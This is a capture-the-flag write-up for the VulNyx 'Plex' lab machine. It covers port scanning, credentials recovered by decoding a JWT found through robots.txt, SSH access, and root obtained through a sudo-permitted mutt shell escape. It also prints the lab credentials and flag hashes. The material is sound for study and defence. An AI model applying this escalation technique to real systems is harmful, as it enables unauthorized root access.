# [VulNyx](https://vulnyx.com/) – Plex Writeup

<img width="845" height="457" alt="image" src="https://github.com/user-attachments/assets/71096a7c-fad4-4661-8dd5-319012566cea" />

## 🔍 Key Vulnerabilities

- SSH service running on a non-standard port.
- Sensitive credentials exposed through a hidden web directory.
- JWT token containing plaintext username and password.
- Insecure sudo configuration allowing root execution of Mutt.
- Shell escape functionality in a privileged text-based application.

---

# 🔎 Enumeration

## Port Scanning

First, scan the target IP address using Nmap to identify open ports and running services.

```bash
nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.191
```

**Results:**

```text
$ nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.191
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-18 03:43 -0800
Nmap scan report for 192.168.29.191
Host is up (0.00030s latency).
Not shown: 65534 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
21/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u4 (protocol 2.0)
| ssh-hostkey: 
|   2048 56:9b:dd:56:a5:c1:e3:52:a8:42:46:18:5e:0c:12:86 (RSA)
|   256 1b:d2:cc:59:21:50:1b:39:19:77:1d:28:c0:be:c6:82 (ECDSA)
|_  256 9c:e7:41:b6:ad:03:ed:f5:a1:4c:cc:0a:50:79:1c:20 (ED25519)
|_ftp-bounce: ERROR: Script execution failed (use -d to debug)
MAC Address: 08:00:27:98:BB:9A (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 34.87 seconds
```

We discovered an unusual configuration.

Port `21` is commonly associated with FTP, but the Nmap scan identifies an OpenSSH service running on it.

This suggests that SSH has been configured to listen on a non-standard port.

## Confirming the SSH Service

Attempt to connect to the target using SSH on port `21`.

```bash
$ ssh -p21 root@192.168.29.191
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
root@192.168.29.191's password:
```

The server prompts for a password, confirming that the SSH service is accessible on this port.

Since we do not have credentials yet, move on to web enumeration.

## Web Server Enumeration

Use `curl` to inspect the HTTP response on port `21`.

```bash
curl -I 192.168.29.191:21
```

**Output:**

```text
$ curl -I 192.168.29.191:21 
HTTP/1.1 200 OK
Date: Fri, 18 Dec 2026 11:53:04 GMT
Server: Apache/2.4.38 (Debian)
Last-Modified: Wed, 28 Feb 2024 17:50:38 GMT
ETag: "31-61274c7cf8519"
Accept-Ranges: bytes
Content-Length: 49
Content-Type: text/html
```

Interestingly, the same port responds to HTTP requests and identifies an Apache web server.

Retrieve the page content:

```bash
curl http://192.168.29.191:21/
```

**Output:**

```text
$ curl  http://192.168.29.191:21/  

Hello Bro!
You only need a port to be happy...
```

The message hints that the port itself may be an important part of the challenge.

## Directory Enumeration

Use Gobuster to enumerate web directories and files.

```bash
gobuster dir -u http://192.168.29.191:21/ -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
```

**Results:**

```text
$ gobuster dir -u http://192.168.29.191:21/ -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt 
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.29.191:21/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.hta                 (Status: 403) [Size: 279]
.htaccess            (Status: 403) [Size: 279]
.htpasswd            (Status: 403) [Size: 279]
index.html           (Status: 200) [Size: 49]
robots.txt           (Status: 200) [Size: 58]
server-status        (Status: 200) [Size: 5053]
Progress: 4751 / 4751 (100.00%)
===============================================================
Finished
===============================================================
```

The `robots.txt` file is particularly interesting because it may disclose directories that are hidden from normal browsing.

---

# 🔑 Credential Discovery – Hidden Directory and JWT

## Inspecting robots.txt

Retrieve the contents of `robots.txt`.

```bash
curl http://192.168.29.191:21/robots.txt
```

**Output:**

```text
$ curl  http://192.168.29.191:21/robots.txt 
User-agent: *
Disallow: /9a618248b64db62d15b300a07b00580b
```

The file reveals a disallowed directory: `/9a618248b64db62d15b300a07b00580b`.

Although the directory is disallowed for crawlers, it is still accessible directly.

## Accessing the Hidden Directory

Retrieve the contents of the discovered directory.

```bash
curl http://192.168.29.191:21/9a618248b64db62d15b300a07b00580b/
```

**Output:**

```text
$ curl  http://192.168.29.191:21/9a618248b64db62d15b300a07b00580b/
eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiIiLCJpYXQiOm51bGwsImV4cCI6bnVsbCwiYXVkIjoiIiwic3ViIjoiIiwiaWQiOiIxIiwidXNlcm5hbWUiOiJtYXVybyIsInBhc3N3b3JkIjoibUB1UjAxMjMhIn0.zMeVhhqARJ6YzuMtwahGQnegFDhF7r0BCPf3H9ljDIk
```

This appears to be a JSON Web Token (JWT).

The token uses the `HS256` signing algorithm.

## Decoding the JWT

A JWT consists of three Base64URL-encoded components: `Header.Payload.Signature`.

The payload can be decoded to inspect the stored claims.

Use the following command:

```bash
curl -s http://192.168.29.191:21/9a618248b64db62d15b300a07b00580b/ | cut -d '.' -f 2 | base64 -d 2>/dev/null | jq
```

**Decoded Payload:**

```json
$ curl -s http://192.168.29.191:21/9a618248b64db62d15b300a07b00580b/ | cut -d '.' -f 2 | base64 -d 2>/dev/null | jq

{
  "iss": "",
  "iat": null,
  "exp": null,
  "aud": "",
  "sub": "",
  "id": "1",
  "username": "mauro",
  "password": "m@uR0123!"
}

```

The JWT payload contains a username and password.

<badge color="success">Credentials discovered</badge>

```text
Username: mauro
Password: m@uR0123!
```

The token's payload is readable without its signing key. Decoding the payload does not verify the JWT signature, but the discovered credentials can now be tested against SSH.

---

# 🐚 Initial Access – mauro

##  SSH Login

Connect to the target using the discovered credentials.

```bash
ssh -p 21 mauro@192.168.29.191
```

**Output:**

```text
$ ssh -p21 mauro@192.168.29.191
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
mauro@192.168.29.191's password: 
mauro@plex:~$ id ; whoami ; hostname
uid=1000(mauro) gid=1000(mauro) grupos=1000(mauro)
mauro
plex
mauro@plex:~$ 
```

We have successfully logged in as `mauro`.

---

# 👑 Privilege Escalation – Mutt to Root

## Sudo Enumeration

Check the sudo permissions available to the current user.

```bash
sudo -l
```

**Output:**

```text
mauro@plex:~$ sudo -l
Matching Defaults entries for mauro on plex:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User mauro may run the following commands on plex:
    (root) NOPASSWD: /usr/bin/mutt
mauro@plex:~$ 
```

The `mauro` user is permitted to execute `/usr/bin/mutt` as root without entering a password.

## Understanding Mutt

`mutt` is a text-based email client commonly used on Linux and Unix-like systems.

It provides an interactive interface and supports shell escapes through its command interface.

Since the binary can be launched with root privileges through sudo, its shell escape functionality can potentially provide a `root` shell.

## Launching Mutt as Root

Execute Mutt with sudo.

```bash
sudo -u root /usr/bin/mutt
```

Mutt opens its interactive interface.

<img width="1918" height="938" alt="image" src="https://github.com/user-attachments/assets/a5475dd1-f4d0-4a38-9625-c915c20423e2" />

To launch a shell:

- Press `!` to access the shell command prompt.
- Leave the command prompt empty.
- Press Enter.

This invokes the default shell from the privileged Mutt process.

## Verifying Root Access

Once the shell opens, Verify:

```text
mauro@plex:~$ sudo -u root /usr/bin/mutt
root@plex:~# id; whoami ; hostname
uid=0(root) gid=0(root) grupos=0(root)
root
plex
root@plex:~# 
```

We have successfully escalated from `mauro` to `root`.

<badge color="success">Root access obtained</badge>

---

# 🏁 Retrieving the Flags

## User Flag

```bash
cat /home/mauro/user.txt
```

**Output:**

```text
root@plex:~# cat /home/mauro/user.txt 
05135a0133cbb692dc66761e5d99364a
```

## Root Flag

```bash
cat /root/root.txt
```

**Output:**

```text
root@plex:~# cat /root/root.txt 
943f08fb32181d5f8171332146f39e41
```



---

# Key Takeaways

1. Never assume that a service is running on its default port.
2. Nmap service detection can reveal unexpected services on non-standard ports.
3. Inspect `robots.txt` because it may disclose hidden application paths.
4. JWT payloads are Base64URL-encoded and can be decoded without the signing key.
5. Decoding a JWT does not verify its signature or establish token authenticity.
6. Avoid storing sensitive credentials in client-accessible JWT payloads.
7. Always enumerate sudo permissions during privilege escalation.
8. Applications with shell escape functionality can become dangerous when executed with elevated privileges.
9. Restrict sudo permissions to commands that cannot provide unintended root access.

---

**Learn → Break → Defend → Repeat**

## **Author:** [zer0arc4](https://github.com/zer0arc4)
